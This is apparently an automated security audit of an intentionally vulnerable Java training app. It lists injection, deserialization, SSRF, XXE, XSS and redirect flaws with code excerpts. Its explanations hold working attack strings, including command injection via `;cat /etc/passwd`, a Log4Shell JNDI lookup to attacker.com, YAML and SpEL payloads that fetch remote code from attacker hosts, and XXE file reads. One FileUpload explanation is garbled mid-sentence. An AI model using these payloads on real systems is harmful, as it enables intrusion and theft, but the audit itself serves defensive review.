
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] RMI service exposed without authentication (deserialization attack surface)
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-502
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI registry is created on port 1099 with no authentication, no security manager/policy, and no transport-level restrictions (e.g., `RMIClientSocketFactory` limiting binds to localhost). Any network-reachable client can connect to the registry and invoke remote methods. Java RMI endpoints accept arbitrary serialized objects during remote invocation; if any gadget classes are present on the classpath, an attacker can achieve remote code execution via deserialization (classic RMI registry/JRMP attacks, e.g., ysoserial `JRMPListener`/`Registry` payloads). Impact: unauthenticated remote code execution on the host running this server.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The user-supplied `filepath` parameter is concatenated directly into a command executed via `sh -c`. An attacker can request `/codeinject?filepath=/tmp;cat /etc/passwd` to inject arbitrary shell commands, achieving full remote code execution on the server.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` request header is concatenated into a shell command executed with `sh -c`. Sending `Host: hacked by joychou;cat /etc/passwd` (or any injected command) to `/codeinject/host` yields arbitrary command execution, with output returned in the HTTP response.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin with Credentials — CORS Misconfiguration
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-31`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The `Access-Control-Allow-Origin` header is set to the attacker-controlled `Origin` header without any validation, combined with `Access-Control-Allow-Credentials: true`. An attacker hosting `evil.com` can have a victim's browser send a credentialed request to `/cors/vuln/origin`; the response reflects `Origin: https://evil.com` with credentials allowed, so the attacker's JavaScript can read the response (the sensitive `info` JSON, or any user data) cross-origin, enabling data theft against authenticated users.

### [MEDIUM] Origin Whitelist Bypass via Null-Origin Reflection in Manual CORS Check
- **File**: `src/main/java/org/joychou/controller/Cors.java:104-116`
- **CWE**: CWE-346 (Origin Validation Error)
- **Evidence**:
```java
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```
- **Explanation**: When the `Origin` header is absent, the check is skipped entirely and the endpoint still returns user info (`LoginUtils.getUserInfo2JsonStr`) with `Access-Control-Allow-Credentials: true`. Requests without an `Origin` header can be crafted from cross-origin contexts (e.g., via sandboxed iframes sending `Origin: null`, or non-browser clients), and depending on `SecurityUtil.checkURL` semantics (e.g., suffix/substring matching on the origin), attacker origins like `eviljoychou.org` or `http://joychou.org.evil.com` may pass the whitelist check, allowing credentialed cross-origin data theft.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie value is fully attacker-controlled and is Base64-decoded then passed directly to a native `ObjectInputStream.readObject()` with no class filtering. An attacker can supply a ysoserial gadget payload (e.g., CommonsCollections5, as noted in the code's own comment) to achieve unauthenticated remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via enableDefaultTyping (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-93`
- **CWE**: CWE-502
- **Evidence**:
```
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `payload` request parameter is deserialized with `enableDefaultTyping()` and target type `Object.class`, allowing the attacker to instantiate arbitrary classes from the classpath (e.g., `JndiRealmFactory` triggering JNDI injection to a malicious LDAP server, per the comment in the code). This yields unauthenticated remote code execution.

### [MEDIUM] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-502
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "secured" endpoint relies on a blacklist-based `ObjectInputStream` subclass. Blacklists are inherently incomplete: any gadget class not on the list (new gadgets, other libraries on the classpath) can still be deserialized for RCE. A whitelist (allow-list of expected classes) should be used instead.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson deserialization leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The controller passes attacker-controlled POST body directly to `JSON.parseObject` without disabling autoType. Depending on the fastjson version, an attacker can supply a `{"@type": ...}` payload (e.g., the `TemplatesImpl` gadget shown in `main` at line 32, or JNDI-based gadgets like `JdbcRowSetImpl`) to achieve arbitrary code execution via RCE. The endpoint returns exception details, aiding exploitation. Impact: unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal in file upload via attacker-controlled filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` (also lines 92, 144, 176-178)
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled and is concatenated directly to `/tmp/` without any sanitization or basename extraction. A multipart filename such as `../../etc/cron.d/evil` (or `..\..\webapps\app.jsp` on Windows) causes `Files.write` to resolve outside the upload directory, allowing arbitrary file write. In `/file/upload` (line 50-74) there is no validation at all, so an attacker can overwrite arbitrary files writable by the application user (e.g., overwrite configuration, cron jobs, or drop a webshell if the path is web-served), leading to remote code execution. The same flaw exists in `uploadPicture` (line 144) and in `convert()` (line 178), where the traversal also bypasses the suffix whitelist (e.g., filename `../../x.jpg/../evil.jsp` passes the `.jsp`... more precisely `../../evil.jsp%00`-style tricks aside, `../../x.jpg` traversal alone achieves arbitrary write). Impact: arbitrary file write → potential RCE.

### [MEDIUM] Race condition on shared static state in upload endpoint
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a static field written in `convert()` and read in `deleteFile(randomFilePath)` (line 132). With concurrent requests, one thread can delete another request's temp file, or a temp file can be left on disk. An attacker can exploit this race to keep a crafted file on disk past validation (e.g., timing requests so another thread's `deleteFile` call misses their file), undermining the cleanup logic that backs the picture-validation controls.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] Session JWT cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-44`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT used for authentication is stored in a cookie that is never marked `HttpOnly`. If any XSS vulnerability exists elsewhere in the application, attacker-injected JavaScript can read `document.cookie` and exfiltrate the JWT, allowing session hijacking. `setSecure(true)` is correctly set, but `cookie.setHttpOnly(true)` is missing.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI lookup injection via user input logged with Log4j
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (improper neutralization of special elements used in an expression statement / JNDI injection, CWE-502-adjacent RCE)
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-controlled `token` request parameter is passed directly to Log4j 2 logging. If a vulnerable Log4j 2 version (< 2.15, ideally < 2.17) is on the classpath and the log level for this logger is enabled (the comment notes default configs at error level are affected), a request such as `/log4j?token=${jndi:ldap://attacker.com/x}` triggers message substitution, causing the server to perform an LDAP/RMI lookup to the attacker's server and load a remote class, resulting in unauthenticated remote code execution. Remediation: upgrade Log4j to ≥ 2.17.1 (or remove the vulnerable dependency), and never log unsanitized user input.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal in `/path_traversal/vul`
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
```
- **Explanation**: The user-supplied `filepath` parameter is passed directly to file reading with no validation or canonicalization. An attacker can supply `../../../../../etc/passwd` (or an absolute path like `/etc/shadow`) to read arbitrary files on the server, with contents returned base64-encoded in the HTTP response. The `/path_traversal/sec` endpoint is protected by `SecurityUtil.pathFilter`, but the `/vul` endpoint has no such check.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The attacker-controlled request body is executed directly as a QLExpress script with no sandbox restrictions. QLExpress allows arbitrary Java method calls, so an attacker can load a remote class via `URLClassLoader` (as shown in the code comment) or call `Runtime.getRuntime().exec(...)` to achieve full remote code execution on the server.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()`. Any unauthenticated user can execute arbitrary OS commands, e.g. `GET /rce/runtime/exec?cmd=id`, and read the output in the response.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The user-controlled `cmd` parameter is executed through `/bin/sh -c`, allowing arbitrary shell command execution (command chaining with `;`, `&&`, etc.) by any unauthenticated caller via `/rce/ProcessBuilder?cmd=...`.

### [CRITICAL] Remote Code Execution via JavaScript Engine URL Loading
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is interpolated into a Nashorn `load()` call and evaluated. An attacker hosts a malicious JS file that invokes `java.lang.Runtime.getRuntime().exec(...)` and points `jsurl` at it, achieving full remote code execution (also SSRF via the URL fetch).

### [CRITICAL] Unsafe YAML Deserialization Leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: SnakeYAML's default constructor allows instantiating arbitrary classes via `!!` tags. An attacker supplies a payload like `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]` to load a remote jar and execute arbitrary code.

### [CRITICAL] Arbitrary Code Execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is evaluated as Groovy code. An attacker sends `?content="id".execute()` (or any Groovy/Java code) to execute arbitrary commands with the application's privileges.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed with a raw `Statement`. An attacker can supply e.g. `?username=' OR '1'='1` or a UNION/stacked payload to bypass the WHERE clause, dump arbitrary table contents (including password hashes returned in the response), and depending on DB privileges read/write files or execute OS commands via the database.

### [CRITICAL] SQL Injection despite use of PreparedStatement (no placeholder)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149-150`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The user input is concatenated into the SQL string before it is passed to `prepareStatement`, so parameterization never happens. The same payloads as a classic injection work (e.g. `?username=joychou' or 'a'='a`), leading to full data disclosure or manipulation.

### [HIGH] SQL Injection via MyBatis `${}` mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The controller passes raw user input to a mapper that interpolates it into the SQL (documented as `where username = 'joychou' or '1'='1'`), i.e. a `${}` usage. Attackers can inject arbitrary SQL conditions or UNION queries to extract all user records including passwords.

### [HIGH] SQL Injection via MyBatis `${}` in LIKE clause (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: The mapper builds `like '%${username}...'` without parameterization, allowing injection of `' or '1'='1` to return every row, or UNION-based payloads to read other tables.

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is interpolated into an `ORDER BY` clause where bind parameters cannot be used, and no allow-list is applied in this endpoint. An attacker can inject e.g. `?sort=id desc--` or use `CASE WHEN`/error-based payloads to extract arbitrary data from the database.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF via user-controlled URL with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` request parameter is passed directly to `HttpUtils.URLConnection` with no scheme or host validation. An attacker can fetch `file:///etc/passwd`, internal `http://169.254.169.254/` metadata, or scan internal services; responses are returned to the attacker.

### [CRITICAL] SSRF via user-controlled URL (HttpURLConnection)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No validation of `url`; supports `file`, `ftp`, `http` protocols and follows redirects, allowing reading local files and accessing internal network resources with response content reflected back.

### [CRITICAL] SSRF via arbitrary protocol in openStream file download
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-130`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
```
- **Explanation**: `new URL(url).openStream()` with attacker-controlled `url` and no scheme/IP checks allows `file:///etc/passwd`, `http://169.254.169.254/latest/meta-data/`, jar/ftp schemes, etc. File contents are streamed back in the HTTP response.

### [HIGH] SSRF via HttpAsyncClients without checks
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: Unvalidated `url` passed to an HTTP client that follows redirects; attacker can reach internal services and receive the response body.

### [HIGH] SSRF via RestTemplate without validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    ...
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: `url` is not validated and redirects are followed, enabling requests to internal hosts/cloud metadata with the response returned to the attacker.

### [HIGH] SSRF via Hutool HttpUtil.get
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: Attacker-controlled `url` fetched directly with no scheme/host/IP restrictions; response body is reflected, enabling internal network access and cloud metadata theft.

### [MEDIUM] SSRF bypassable via DNS rebinding (TOCTOU on DNS check)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The URL is validated by resolving DNS, then fetched separately. Setting the negative TTL to 0 and the check-then-fetch gap allows a DNS rebinding attack: the hostname resolves to a public IP during validation and to an internal IP (e.g., 169.254.169.254) during the actual request, bypassing the SSRF protection.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The user-supplied `template` request parameter is passed directly to `Velocity.evaluate()`, which evaluates it as a Velocity template. An attacker can inject Velocity directives/expressions (e.g., `#set($e="e");$e.getClass().forName("java.lang.Runtime")...`) to invoke arbitrary Java methods via reflection, achieving unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection via user-controlled input
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
ExpressionParser parser = new SpelExpressionParser();
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The `value` request parameter is parsed and evaluated as a SpEL expression with the default `StandardEvaluationContext`, which allows type references and method invocation. An attacker can send e.g. `T(java.lang.Runtime).getRuntime().exec("curl http://evil/shell.sh")` to `/spel/vuln1` to achieve arbitrary remote code execution on the server.

### [CRITICAL] SpEL Expression Injection via TemplateParserContext
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **CWE**: CWE-917
- **Explanation**: Although a `TemplateParserContext` is used, the evaluation context is still a full `StandardEvaluationContext`. An attacker sends `#{T(java.lang.Runtime).getRuntime().exec('sh -c $@|sh 0 echo command')}` to `/spel/vuln2`, and the embedded expression is evaluated with full type/method access, resulting in arbitrary code execution.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via user-controlled `url` parameter
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-33`
- **CWE**: CWE-601
- **Evidence**:
```
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` parameter is concatenated directly into a Spring `redirect:` view. An attacker can supply an absolute URL (e.g. `?url=https://evil.com`) causing the server to issue a redirect to an attacker-controlled site, enabling phishing and OAuth/token-leak attacks.

### [HIGH] Open Redirect via `Location` header injection
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:43-45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The user-supplied `url` is set as the `Location` header without validation, allowing redirects to arbitrary external domains (e.g. `?url=https://evil.com`). Because the status is 301, browsers may cache the redirect, amplifying the phishing impact.

### [HIGH] Open Redirect via `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:55-56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` is called with unvalidated user input, allowing an attacker to redirect victims to any external URL (e.g. `?url=https://evil.com`) for phishing or to abuse the trusted origin in OAuth/SSO flows. The secured variant at line 86 (`SecurityUtil.checkURL`) shows the intended fix that is missing here.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The user-supplied `xss` parameter is returned verbatim in the HTTP response body with `text/html` content type (Spring `@ResponseBody` on a String). An attacker can craft a URL like `/xss/reflect?xss=<script>alert(1)</script>` and have a victim click it, executing arbitrary JavaScript in the victim's session context (cookie theft, session hijacking, defacement).

### [HIGH] Stored XSS via cookie value reflected without encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-46, 55-59`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The `/xss/stored/store` endpoint stores an attacker-controlled string into the `xss` cookie, and `/xss/stored/show` returns the cookie value unescaped in the response body. An attacker can set a malicious cookie value (e.g., via a request to `/store` or by setting the cookie client-side on the victim's browser) containing `<script>` payloads; when the victim visits `/xss/stored/show`, the payload executes in the application's origin, enabling session hijacking or persistent compromise.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XStream deserialization allowing RCE
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, disabling XStream's type security framework entirely. An attacker can POST a crafted XML payload (e.g., using gadget chains like `EventHandler`, `ProcessBuilder`, or dynamic-proxy-based chains available on the classpath) to instantiate arbitrary classes and invoke methods, resulting in remote code execution. Even on patched XStream versions, granting `AnyTypePermission` re-enables known deserialization gadget attacks. Impact: full server compromise. Fix: remove `AnyTypePermission` and whitelist only the concrete types that need to be deserialized (e.g., `xstream.allowTypes(new Class[]{User.class})`).

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in XMLReader parsing of user-supplied body
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The default `XMLReader` resolves external entities. A POST to `/xxe/xmlReader/vuln` with a DTD declaring an external entity (`<!ENTITY xxe SYSTEM "file:///etc/passwd">`) causes the parser to fetch and process the entity, enabling local file read, internal SSRF, or (with parameter entities) out-of-band data exfiltration.

### [HIGH] XXE in JDOM SAXBuilder parsing of user-supplied body
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` with default configuration enables external entity resolution. Attacker-controlled XML at `/xxe/SAXBuilder/vuln` can read local files or perform SSRF via external entities.

### [HIGH] XXE in dom4j SAXReader parsing of user-supplied body
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: `SAXReader` defaults allow external entities. POST to `/xxe/SAXReader/vuln` with a malicious DTD yields local file disclosure / SSRF.

### [HIGH] XXE in SAXParser parsing of user-supplied body
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory.newInstance()` has no hardening features set; external entities are resolved. Exploitable at `/xxe/SAXParser/vuln` for file read/SSR.

### [HIGH] XXE in Apache Digester parsing of user-supplied body
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `Digester` uses an unhardened SAX parser internally. `/xxe/Digester/vuln` accepts attacker XML that resolves external entities, enabling file disclosure and SSRF.

### [HIGH] XXE in DocumentBuilder with response of parsed content
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: No DTD/entity hardening, and the parsed node text is returned in the HTTP response. This is a non-blind XXE at `/xxe/DocumentBuilder/vuln`: an attacker embeds `<!ENTITY xxe SYSTEM "file:///etc/passwd">` inside a node and reads the file contents directly in the response.

### [HIGH] XXE via XInclude in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled without restricting external resources. At `/xxe/DocumentBuilder/xinclude/vuln`, an attacker supplies `<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>` to read local files (results logged via `response()`), or uses remote `href` for SSRF.

### [HIGH] XXE in XMLReader obtained from default SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` from an unconfigured factory resolves external entities. `/xxe/XMLReader/vuln` is exploitable for local file read and SSRF.

### [HIGH] XXE in dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` on vulnerable dom4j versions (< 2.1.1) resolves external entities. POST to `/xxe/DocumentHelper/vuln` with an entity-declaring DTD enables file read/SSRF (per the code comment, fixed only by upgrading dom4j ≥ 2.1.1).

### [HIGH] XXE via Spring Data ProjectedPayload (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-427`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
- **Explanation**: XMLBeam `ProjectedPayload` binding of the raw request body is vulnerable to CVE-2018-1259 when using a vulnerable xmlbeam/Spring Data combination: the internal XML parser resolves external entities. A POST with an entity-based payload to `/xxe/xmlbeam/vuln` allows local file read or SSRF; the entity content is even reflected via `user.getUserName()` in the response.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection in XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
